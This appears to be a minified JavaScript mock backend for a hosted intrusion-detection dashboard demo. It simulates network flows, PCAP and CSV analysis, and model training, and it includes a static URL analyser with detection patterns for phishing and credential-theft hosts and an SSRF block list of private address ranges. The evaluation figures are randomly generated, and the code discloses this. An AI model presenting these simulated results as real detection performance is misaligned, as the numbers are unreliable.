 return Object.keys(FAM).map(k=>{const c=FAM[k],lr=k==='LogisticRegression',p=atk?(lr?rf(.93,.999):1-R()*1e-5):(lr?rf(.002,.09):R()*4e-4);return{family:k,p_nonnormal:p,threshold:c.threshold,flagged:p>=c.threshold,val_macro_f1:c.val_macro_f1,test_fpr:c.test_fpr,test_fnr:c.test_fnr}})}

/* ---------- URL analysis (static, same rules of thumb as the server) ---------- */
function analyzeUrl(raw){raw=String(raw||'').trim();const base={input:raw,mode:'LOCAL ANALYSIS ONLY',fetched:false,indicators:[],score:0,reputation:{status:'NOT_CONFIGURED',note:'No external reputation provider configured.'},intel:null};
 let u;try{u=new URL(/^[a-z][a-z0-9+.-]*:\/\//i.test(raw)?raw:'http://'+raw)}catch(e){u=null}
 if(!u||!/^https?:$/.test(u.protocol)||!u.hostname||/\s/.test(raw)||!/[a-z0-9]/i.test(u.hostname))return{...base,verdict:'INVALID_URL',explanation:'That is not a valid http or https URL. Example: https://example.com/path'};
 const h=u.hostname.toLowerCase(),I=[],ip=/^\d{1,3}(\.\d{1,3}){3}$/.test(h),priv=ip&&/^(10\.|127\.|192\.168\.|169\.254\.|172\.(1[6-9]|2\d|3[01])\.|0\.)/.test(h)||h==='localhost'||h.endsWith('.local')||h.endsWith('.internal');
 if(priv)I.push(`targets non-public ${ip?'IP address':'host'} (${h}): server-side fetching is refused (SSRF protection)`);else if(ip)I.push('host is a raw IP address instead of a name');
 if(u.protocol==='http:')I.push('unencrypted http');if(u.username||raw.split('/')[2]?.includes('@'))I.push('credentials or @ in the authority part (can disguise the real host)');
 if(/(^|\.)xn--/.test(h))I.push('punycode host name (possible look-alike characters)');if(h.split('.').length>4&&!ip)I.push('unusually deep sub-domain chain');
 if(u.port&&!['80','443','8080','8443'].includes(u.port))I.push('non-standard port '+u.port);if(/\.(zip|mov|tk|top|xyz|gq|cf|click|country)$/.test(h))I.push('top-level domain often abused in phishing');
 if(/(login|verify|secure|account|update|signin|wallet|bank)/.test(h)&&h.includes('-'))I.push('credential-themed words in a hyphenated host name');if(raw.length>110)I.push('very long URL ('+raw.length+' characters)');
 if((raw.match(/%[0-9a-f]{2}/gi)||[]).length>6)I.push('heavy percent-encoding');if(/\.(exe|scr|bat|js|vbs|apk)(\?|$)/i.test(u.pathname))I.push('path ends in an executable file type');
 const it=intel.find(x=>x.ip===h),verdict=priv?'BLOCKED_TARGET':I.length>=2||it&&it.kind==='malicious'?'SUSPICIOUS_PATTERNS':'NO_PATTERNS_MATCHED';
 return{...base,indicators:I,score:I.length,scheme:u.protocol.slice(0,-1),host:h,ascii_host:h,port:u.port?+u.port:null,path:u.pathname,verdict,intel:it?{kind:it.kind,reason:it.reason,origin:it.origin}:null,
  explanation:priv?`URL points to non-public ${ip?'IP address':'host'} (${h}). It was analyzed statically only and will never be fetched.`:verdict==='SUSPICIOUS_PATTERNS'?'Several lexical indicators matched. This is a static text analysis, not proof that the site is malicious.':'No suspicious lexical patterns matched. This does not prove the site is safe; nothing was fetched.'}}

/* ---------- jobs ---------- */
function job(kind,label,secs,make){const id=hx(12),j=jobs[id]={id,kind,label,status:'RUNNING',progress:0,result:null,error:null},t0=Date.now();
 const iv=setInterval(()=>{if(j.status!=='RUNNING')return clearInterval(iv);j.progress=Math.min(1,(Date.now()-t0)/(secs*1000));if(j.progress>=1){clearInterval(iv);try{j.result=make(false);j.status='COMPLETE'}catch(e){j.status='FAILED';j.error=e.message}}},200);
 j.cancel=()=>{if(j.status!=='RUNNING')return;clearInterval(iv);try{j.result=make(true);j.status='CANCELLED'}catch(e){j.status='FAILED';j.error=e.message}};return{job_id:id}}
function pcapResult(name,size,sample,cancelled){const n=Math.max(8,Math.min(160,sample?ri(34,58):Math.round(size/ri(5200,9800))+ri(6,20)))>>(cancelled?1:0),fl=[],t=now(),dur=rf(40,140);
 const mix=[['normal',.8],['brute_force',.06],['port_scan',.06],['dos',.03],['botnet',.03],['exfiltration',.02]];
 for(let i=0;i<n;i++){let r=R(),k='normal';for(const[m,w]of mix){if(r<w){k=m;break}r-=w}fl.push(mkFlow(k,{source:'PCAP_ANALYSIS',ts:t-R(),burst:ri(6,14)}))}
 const glog=[],by={Header:0,Payload:0,Tail:0},br={},rej=ri(3,13);for(let i=0;i<rej;i++){const g=mkGuard(pick(FAULTS),{source:'PCAP_ANALYSIS'});if(g.action==='Passed')continue;glog.push(g);for(const x of g.findings){by[x.part]++;br[x.id]=(br[x.id]||0)+1}}
 const pk=Math.round(fl.reduce((a,e)=>a+e.pkts,0)),c={Normal:0,Suspicious:0,Attack:0},d={};for(const e of fl){c[e.status]++;d[e.decision]=(d[e.decision]||0)+1}
 const nonip=ri(0,9),fmt=/\.pcapng$/i.test(name)?'pcapng':'pcap';for(const e of fl)send(e);log('operator','pcap_analyzed',{name,flows:n,rejected:glog.length});
 return{label:sample?'PCAP ANALYSIS (generated sample)':'PCAP ANALYSIS',name,parse_stats:{format:fmt,packets_read:pk+glog.length+nonip,packets_decoded:pk,non_ip:nonip,unsupported_linktype:0,malformed:0,fragments:ri(0,3),other_l4:0,truncated_file:false,flows:n,errors:[],cancelled:!!cancelled,protocols:{TCP:pk},guard_rejected:glog.length,halted:false,byte_order:'little',ts_precision:'us',linktype:1},
  decisions:d,model:'READY',flows_total:n,counts:c,flows:fl.sort((a,b)=>b.r.fused-a.r.fused).slice(0,40),duration:dur,guard:{mode:S.guard,inspected:pk+glog.length,passed:pk,rejected:glog.filter(g=>/^Rejected/.test(g.action)).length,flagged:glog.filter(g=>/^Alerted/.test(g.action)).length,blocked:0,byPart:by,byRule:br,log:glog},persisted_guard_entries:glog.length,size:size||pk*ri(380,520)}}
function csvResult(file,text,cancelled){const lines=text.split(/\r?\n/).filter(x=>x.trim()),head=(lines[0]||'').toLowerCase(),rows=Math.max(0,lines.length-1)>>(cancelled?1:0);if(!rows)fail('That CSV has a header but no data rows.');
 const cols=head.split(','),cic=/flow duration|tot fwd pkts|total fwd packets/.test(head),unsw=/sbytes|attack_cat|sttl/.test(head),known=['duration','packets','bytes','port','proto','syn','len','rate','pkts','dur'].filter(k=>cols.some(c=>c.includes(k)));
 if(!cic&&!unsw&&known.length<2)fail('The active model cannot use this file: none of its flow features (duration, packets, bytes, port, protocol, flag counts) were found in the header: '+cols.slice(0,6).join(', ')+(cols.length>6?', …':''));
 const labeled=/(^|,)\s*"?(label|attack_cat|class)"?\s*(,|$)/.test(head),share=rf(.05,.3),att=Math.round(rows*share*rf(.7,.95)),sus=Math.round(rows*rf(.004,.03)),nor=Math.max(0,rows-att-sus),w=[rf(.2,.5),rf(.1,.4),rf(.1,.3),rf(.05,.2)],ws=w.reduce((a,b)=>a+b),cat={normal:nor};
 ['dos','port_scan','brute_force','botnet'].forEach((k,i)=>cat[k]=Math.round(att*w[i]/ws));
 const r={label:'CSV ANALYSIS',mode:labeled?'Labeled evaluation':'Prediction only',adapter:cic?'CIC-IDS2017':unsw?'UNSW-NB15':'generic',rows,model_profile:S.profile,events_stored:Math.min(rows,500),adapter_note:cic?'Flow Duration and Flow IAT Mean converted from microseconds to seconds.':unsw?'This layout has no ports or TCP flag counts; those features were imputed.':'Columns matched by alias.',
  decisions:{NORMAL:nor,SUSPICIOUS:sus,MALICIOUS:att},predicted_categories:cat,compatibility:{missing:unsw?['dst_port','syn_count','fin_count','rst_count','psh_count','ack_count']:cic?[]:['mean_iat','psh_count'].filter(()=>R()<.6)},evaluation:null,evaluation_note:''};
 if(labeled){const pos=att+sus,fn=Math.round(pos*rf(.002,.03)),fp=Math.round(nor*rf(.004,.02)),tp=pos-fn+0,tn=nor-fp;r.evaluation={accuracy:(tp+tn)/rows,precision:tp/Math.max(1,tp+fp),recall:tp/Math.max(1,tp+fn),f1:2*tp/Math.max(1,2*tp+fp+fn),false_positive_rate:fp/Math.max(1,fp+tn),false_negative_rate:fn/Math.max(1,fn+tp),tp,fp,fn,tn,per_class_recall:{dos:rf(.97,1),port_scan:rf(.96,1),brute_force:rf(.93,1),botnet:rf(.9,.995)}};
  r.evaluation_note='Hosted demo: this evaluation is simulated in your browser. Run NetSentinel locally to score the file with the trained model.'}
 T.lastSrc='CSV_ANALYSIS';T.lastTs=now();log('operator','csv_analyzed',{name:file.name,rows});return r}
function trainResult(){const j=x=>Math.max(0,x*rf(.7,1.3));restampModel(new Date());const b=MODEL.metrics.binary_at_threshold;b.false_positive_rate=j(b.false_positive_rate);MODEL.metrics.per_class.accuracy=Math.min(.9995,MODEL.metrics.per_class.accuracy*rf(.997,1.003));
 for(const c of MODEL.candidates)c.fit_seconds=+j(c.fit_seconds).toFixed(2);S.thr=S.cal;S.over=false;log('operator','model_trained',{profile:'synthetic',version:MODEL.model_version});return{algorithm:MODEL.algorithm,model_version:MODEL.model_version,binary_at_threshold:b}}
function eventsCsv(){const q=v=>{v=String(v??'');if(/^[=+\-@]/.test(v))v="'"+v;return/[",\n]/.test(v)?'"'+v.replace(/"/g,'""')+'"':v};
 return new Blob([['id,time,source,src_ip,dst_ip,dst_port,protocol,decision,category,p_nonnormal,risk_score,response'].concat(events.slice(-5000).map(e=>[e.id,new Date(e.ts*1000).toISOString(),e.source,e.src,e.dst,e.port,e.proto,e.decision,e.guess,e.r.p.toFixed(6),e.r.risk.toFixed(6),e.response.action].map(q).join(','))).join('\n')],{type:'text/csv'})}

/* ---------- router ---------- */
async function api(path,opts){opts=opts||{};const m=(opts.method||'GET').toUpperCase(),[p,qs]=path.split('?'),B=opts.body instanceof FormData?opts.body:opts.body||{},seg=p.split('/').filter(Boolean);await sleep(ri(40,170));
 const r=route(m,p,seg,B,new URLSearchParams(qs||''));return r instanceof Blob?r:r instanceof Promise?r:clone(r)}
function route(m,p,seg,B,Q){
 if(p==='/auth/login'){const u=String(B.username||'').trim();if(!u)fail('Enter a username.');log(u,'login',{mode:'hosted demo'});return{token:'demo.'+hx(24),user:u,expires_in:3600}}
 if(p==='/auth/me')return{user:'demo'};
 if(p==='/ui/bootstrap')return{events:events.slice(-300),summary:summary(),guard:{stats:gstats(),log:G.log.slice(0,150)},settings:settings(),capture:{...cap},intel,quarantine:quar};
 if(p==='/ui/summary')return summary();
 if(p==='/model/info')return modelInfo();
 if(p==='/model/profile'){if(B.profile!=='synthetic')fail('MODEL NOT TRAINED for profile '+B.profile+'. The hosted demo ships only the synthetic profile.');return settings()}
 if(p==='/model/compare')return compare(B.features||{});
 if(p==='/model/train'){if(B.profile!=='synthetic')fail('Benchmark datasets are not bundled with the hosted demo. Train the synthetic profile here, or run NetSentinel locally with the dataset CSVs in datasets/.');return job('train','Training synthetic',rf(5,8),()=>trainResult())}
 if(p==='/settings'){if(m==='POST'){if(B.reset_threshold){S.thr=S.cal;S.over=false}if(typeof B.threshold==='number'){S.thr=Math.min(.95,Math.max(.05,B.threshold));S.over=Math.abs(S.thr-S.cal)>1e-9}
   if(typeof B.rules_enabled==='boolean')S.rules=B.rules_enabled;if(B.response_mode)S.resp=B.response_mode;if(B.family&&FAM[B.family])S.family=B.family;if(B.guard_mode)S.guard=B.guard_mode;if(typeof B.guard_checksums==='boolean')S.cks=B.guard_checksums;log('operator','settings_changed',B)}return settings()}
 if(p==='/capture/interfaces')return{available:true,interfaces:IFACES};
 if(p==='/capture/start'){cap={...cap,state:'RUNNING',interface:B.interface||IFACES[0],session_id:hx(12),error:null};log('operator','capture_started',{interface:cap.interface});return{...cap}}
 if(p==='/capture/stop'){cap={...cap,state:'STOPPED',error:null};log('operator','capture_stopped',{});return{...cap}}
 if(p==='/simulate'){const k=B.kind||'normal',n=Math.max(1,Math.min(60,B.n||1));log('operator','simulate',{kind:k,n});
  if(k==='malformed'){const ge=[];for(let i=0;i<n;i++){const g=mkGuard(pick(FAULTS),{source:'SYNTHETIC_SIMULATION'});ge.push(g);send({kind:'guard',...g})}return{session_id:'sim-'+hx(8),label:'SYNTHETIC SIMULATION',kind:k,guard_entries:ge,events:[]}}
  const ev=[],d={};for(let i=0;i<n;i++){const e=mkFlow(k,{source:'SYNTHETIC_SIMULATION',synthetic:true,src:B.src,dst:B.dst,port:B.port,proto:B.proto,burst:n>2?n+ri(0,6):0});e._nog=1;ev.push(e);d[e.decision]=(d[e.decision]||0)+1;send(e)}
  return{session_id:'sim-'+hx(8),label:'SYNTHETIC SIMULATION',kind:k,note:B.note||null,events:ev,decisions:d}}
 if(p==='/guard/lab')return LAB.map(x=>({kind:x[0],name:x[1],part:x[2]}));
 if(seg[0]==='guard'&&seg[1]==='lab'&&seg[2]){if(!LAB.some(x=>x[0]===seg[2]))fail('Unknown fault.');return mkGuard(seg[2],{lab:true,src:'198.51.100.'+ri(100,200)})}
 if(p==='/guard/inspect')return inspectHex(B.hex,B.fcs);
 if(p==='/sample/pcap')return job('pcap','sample',rf(1.6,2.6),c=>pcapResult('sample-capture (generated)',0,true,c));
 if(p==='/upload/pcap'){const f=B.get('file');if(!f)fail('No file received.');return job('pcap',f.name,Math.min(7,1.6+f.size/4e6),c=>pcapResult(f.name,f.size,false,c))}
 if(p==='/upload/csv'){const f=B.get('file');if(!f)fail('No file received.');return f.text().then(t=>{let res,err;try{res=csvResult(f,t,false)}catch(e){err=e}const jr=job('csv',f.name,Math.min(6,1.4+f.size/5e6),c=>{if(err)throw err;return c?csvResult(f,t,true):res});return jr})}
 if(seg[0]==='jobs'&&seg[1]){const j=jobs[seg[1]];if(!j)fail('Job not found.');if(seg[2]==='cancel'){j.cancel();return{ok:true}}
  if(seg[2]==='export.csv'){const r=j.result||{},rows=['row,decision,predicted_category,p_nonnormal'];const cats=Object.entries(r.predicted_categories||{});let i=0;for(const[k,n]of cats)for(let c=0;c<n&&i<20000;c++,i++)rows.push([i+1,k==='normal'?'NORMAL':'MALICIOUS',k,(k==='normal'?R()*.03:1-R()*.04).toFixed(4)].join(','));return new Blob([rows.join('\n')],{type:'text/csv'})}
  return{id:j.id,kind:j.kind,label:j.label,status:j.status,progress:j.progress,result:j.result,error:j.error}}
 if(seg[0]==='events'&&seg[1]){const e=events.find(x=>x.id===+seg[1]);if(!e)fail('That event is no longer stored.');return{id:e.id,event_key:e.event_key,ts:e.ts,source:e.source,src_ip:e.src,dst_ip:e.dst,dst_port:e.port,protocol:e.proto,decision:e.decision,status:e.status,detail:{features:details.get(e.id)||{},explanation:e.explanation,reason:e.reason,response:e.response,validation:e.validation}}}
 if(p==='/events'&&m==='DELETE'){events=[];details.clear();T=blank();G=gblank();quar=[];log('operator','events_cleared',{});return{ok:true}}
 if(p==='/analyze-url')return analyzeUrl(B.url);
 if(p==='/datasets/info')return{cicids2017:{official_url:'https://www.unb.ca/cic/datasets/ids-2017.html',note:'Not bundled.',files_found:[],status:'NOT PROVIDED'},'unsw-nb15':{official_url:'https://research.unsw.edu.au/projects/unsw-nb15-dataset',note:'Not bundled.',files_found:[],status:'NOT PROVIDED'}};
 if(p==='/status')return{model:'READY',model_version:MODEL.model_version,profile:S.profile,threshold:S.thr,response_mode:S.resp,enforcement_enabled:false,capture:{...cap},pipeline:{processed:T.flows,duplicates:0,payload_validations_invoked:T.validated},modes:['LIVE CAPTURE','PCAP ANALYSIS','CSV ANALYSIS','SYNTHETIC SIMULATION'],guard:{mode:S.guard}};
 if(p==='/metrics')return metrics();
 if(p==='/intel'){if(m==='POST'){intel=intel.filter(x=>x.ip!==B.ip);intel.unshift({ip:B.ip,kind:B.kind,reason:B.reason,origin:B.origin||'USER',ts:now()});log('operator','intel_added',{ip:B.ip,kind:B.kind})}return intel}
 if(seg[0]==='intel'&&seg[1]&&m==='DELETE'){const ip=decodeURIComponent(seg[1]);intel=intel.filter(x=>x.ip!==ip);log('operator','intel_removed',{ip});return intel}
 if(p==='/quarantine')return quar;
 if(p==='/response/manual'){setQuar(B.ip,B.reason||'Analyst action',B.action==='RELEASE'?'RELEASED':'QUARANTINED');log('operator','manual_response',{ip:B.ip,action:B.action,simulated:true});return{ok:true,simulated:true,registry:quar}}
 if(p==='/reports/summary')return{generated:now(),summary:summary(),metrics:metrics(),model:modelInfo()};
 if(p==='/logs'){const n=+(Q.get('limit')||25);return{total:audit.length,limit:n,offset:0,items:audit.slice(0,n)}}
 if(p==='/reports/events.csv')return eventsCsv();
 fail('Not available in the hosted demo: '+p)}

window.NSDemo={api,stream(fn){subs.add(fn);return{close(){subs.delete(fn)}}}};
const hint=document.getElementById('lhint');if(hint)hint.textContent='Hosted demo: sign in with any name and password. Traffic is simulated in your browser and is different on every visit.';
const pw=document.getElementById('lp');if(pw)pw.placeholder='any password';
})();
